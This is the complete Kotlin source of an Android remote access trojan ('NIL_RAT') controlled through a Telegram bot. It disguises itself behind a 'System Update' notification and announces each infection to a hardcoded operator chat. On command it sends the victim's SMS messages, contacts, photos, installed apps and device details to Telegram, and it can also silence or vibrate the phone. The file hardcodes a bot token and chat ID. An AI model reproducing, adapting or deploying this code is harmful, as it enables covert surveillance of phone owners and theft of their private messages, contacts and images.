package com.nil.rat

import android.annotation.SuppressLint
import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.media.AudioManager
import android.os.*
import android.provider.Settings
import android.provider.Telephony
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

class TelegramService : Service() {
    private val BOT_TOKEN = "9138822449:AAE9fAx2Ulx8nb6G_TOd5iDvK1RT8ekrMaw"
    private val ADMIN_CHAT_ID = "7502475808"
    private val TAG = "NIL_RAT"
    private val client = OkHttpClient.Builder().connectTimeout(30, TimeUnit.SECONDS).readTimeout(30, TimeUnit.SECONDS).build()
    private var lastUpdateId = 0L
    private var isRunning = true
    private lateinit var audioManager: AudioManager

    private val deviceId: String by lazy {
        Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
    }

    private val batteryPercent: Int by lazy {
        val bm = getSystemService(BATTERY_SERVICE) as BatteryManager
        bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    override fun onCreate() {
        super.onCreate()
        audioManager = getSystemService(AUDIO_SERVICE) as AudioManager
        startMyForeground()
        notifyFirstInstall()
    }

    private fun startMyForeground() {
        val channelId = "sys_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_MIN)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        val notification = NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Syncing...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true)
            .build()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(1, notification)
        }
    }

    private fun notifyFirstInstall() {
        val text = """
🟢 RAT INSTALLED 🟢

Model: ${Build.MANUFACTURER} ${Build.MODEL}
Android: ${Build.VERSION.RELEASE}
Battery: $batteryPercent%
Device ID: $deviceId
        """.trimIndent()
        sendMessage(text, null, ADMIN_CHAT_ID)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        CoroutineScope(Dispatchers.IO).launch {
            while (isRunning) {
                try { fetchUpdates() } catch (e: Exception) { Log.e(TAG, e.message ?: "Err") }
                delay(3000)
            }
        }
        return START_STICKY
    }

    private fun fetchUpdates() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}&timeout=10"
        client.newCall(Request.Builder().url(url).build()).execute().use { resp ->
            if (!resp.isSuccessful) return
            val json = JSONObject(resp.body?.string() ?: return)
            val updates = json.optJSONArray("result") ?: return
            for (i in 0 until updates.length()) {
                val upd = updates.getJSONObject(i)
                val uid = upd.getLong("update_id")
                if (uid > lastUpdateId) lastUpdateId = uid
                val msg = upd.optJSONObject("message") ?: upd.optJSONObject("callback_query")?.optJSONObject("message") ?: continue
                val chatId = msg.getJSONObject("chat").getLong("id").toString()
                val text = upd.optJSONObject("message")?.optString("text", "") ?: ""
                val callback = upd.optJSONObject("callback_query")?.optString("data", "") ?: ""

                if (callback.isNotEmpty()) handleCommand(callback, chatId)
                else if (text.isNotEmpty()) {
                    if (text.startsWith("/start") || text.startsWith("/panel")) sendPanel(chatId)
                    else handleCommand(text.replace("/", "").trim(), chatId)
                }
            }
        }
    }

    private fun sendPanel(chatId: String) {
        val kb = JSONObject().apply {
            put("inline_keyboard", JSONArray().apply {
                put(JSONArray().put(JSONObject().put("text", "📡 PING").put("callback_data", "ping"))
                    .put(JSONObject().put("text", "📱 PHONE").put("callback_data", "info")))
                put(JSONArray().put(JSONObject().put("text", "📩 ALL SMS").put("callback_data", "sms"))
                    .put(JSONObject().put("text", "💬 LAST SMS").put("callback_data", "lastsms")))
                put(JSONArray().put(JSONObject().put("text", "🖼️ GALLERY").put("callback_data", "gallery"))
                    .put(JSONObject().put("text", "👥 CONTACTS").put("callback_data", "contacts")))
                put(JSONArray().put(JSONObject().put("text", "👤 USER INFO").put("callback_data", "userinfo"))
                    .put(JSONObject().put("text", "📱 APPS").put("callback_data", "apps")))
                put(JSONArray().put(JSONObject().put("text", "🔇 SILENT").put("callback_data", "silent"))
                    .put(JSONObject().put("text", "🔊 NORMAL").put("callback_data", "normal")))
                put(JSONArray().put(JSONObject().put("text", "📳 VIBRATE").put("callback_data", "vibrate")))
            })
        }
        sendMessage("📱 TARGET PANEL\n---\nSelect an action:", kb, chatId)
    }

    private fun handleCommand(cmd: String, chatId: String) {
        try {
            when (cmd.lowercase().trim()) {
                "ping" -> sendMessage("🟢 PONG! Device is Alive.", null, chatId)
                "info" -> sendMessage(getDeviceInfo(), null, chatId)
                "sms" -> sendMessage(getSms(), null, chatId)
                "lastsms" -> sendMessage(getLastSms(), null, chatId)
                "contacts" -> sendMessage(getContacts(), null, chatId)
                "gallery" -> { sendGallery(chatId); sendMessage("🖼️ Gallery sent.", null, chatId) }
                "userinfo" -> sendMessage(getUserInfo(), null, chatId)
                "apps" -> sendMessage(getInstalledApps(), null, chatId)
                "silent" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT; sendMessage("🔇 Silent.", null, chatId) }
                "normal" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_NORMAL; sendMessage("🔊 Normal.", null, chatId) }
                "vibrate" -> { vibrate(); sendMessage("📳 Vibrating.", null, chatId) }
                else -> sendMessage("❓ Unknown command.", null, chatId)
            }
        } catch (e: Exception) {
            sendMessage("❌ Error: ${e.message}", null, chatId)
        }
    }

    private fun getDeviceInfo(): String = "📱 TARGET INFO\n---\nModel: ${Build.MANUFACTURER} ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nSDK: ${Build.VERSION.SDK_INT}\nBattery: $batteryPercent%\nDevice ID: $deviceId"

    @SuppressLint("Range")
    private fun getSms(): String {
        val sb = StringBuilder("📩 ALL SMS\n---\n")
        contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)?.use { c ->
            while (c.moveToNext()) sb.append("${c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))}: ${c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))}\n---\n")
        }
        return sb.toString().ifEmpty { "No SMS." }
    }

    @SuppressLint("Range")
    private fun getLastSms(): String {
        var result = "No SMS."
        contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, "${Telephony.Sms.DATE} DESC")?.use { c ->
            if (c.moveToFirst()) {
                result = "${c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))}: ${c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))}"
            }
        }
        return "💬 LAST SMS\n---\n$result"
    }

    @SuppressLint("Range")
    private fun getContacts(): String {
        val sb = StringBuilder("👥 CONTACTS\n---\n")
        contentResolver.query(android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)?.use { c ->
            while (c.moveToNext()) sb.append("${c.getString(c.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))}: ${c.getString(c.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER))}\n")
        }
        return sb.toString().ifEmpty { "No contacts." }
    }

    private fun sendGallery(chatId: String) {
        File(Environment.getExternalStorageDirectory().path).walk().filter { it.extension in listOf("jpg", "jpeg", "png") }.take(5).forEach { sendPhoto(it, chatId) }
    }

    private fun sendPhoto(file: File, chatId: String) {
        try {
            val rb = MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", chatId).addFormDataPart("photo", file.name, RequestBody.create("image/*".toMediaTypeOrNull(), file)).build()
            client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto").post(rb).build()).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun vibrate() {
        val v = getSystemService(VIBRATOR_SERVICE) as Vibrator
        if (Build.VERSION.SDK_INT >= 26) v.vibrate(VibrationEffect.createOneShot(1000, VibrationEffect.DEFAULT_AMPLITUDE))
        else v.vibrate(1000)
    }

    private fun getUserInfo(): String = "👤 USER INFO\n---\nModel: ${Build.MODEL}\nManufacturer: ${Build.MANUFACTURER}\nDevice: ${Build.DEVICE}\nAndroid: ${Build.VERSION.RELEASE}\nSDK: ${Build.VERSION.SDK_INT}"

    private fun getInstalledApps(): String {
        val pm = packageManager
        val apps = pm.getInstalledApplications(android.content.pm.PackageManager.GET_META_DATA)
        val sb = StringBuilder("📱 APPS (${apps.size})\n---\n")
        apps.take(50).forEach { sb.append("${it.packageName} (${it.loadLabel(pm)})\n") }
        return sb.toString()
    }

    private fun sendMessage(text: String, replyMarkup: JSONObject? = null, targetChatId: String = ADMIN_CHAT_ID) {
        try {
            val b = FormBody.Builder().add("chat_id", targetChatId).add("text", text)
            if (replyMarkup != null) b.add("reply_markup", replyMarkup.toString())
            client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendMessage").post(b.build()).build()).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { isRunning = false; super.onDestroy() }
}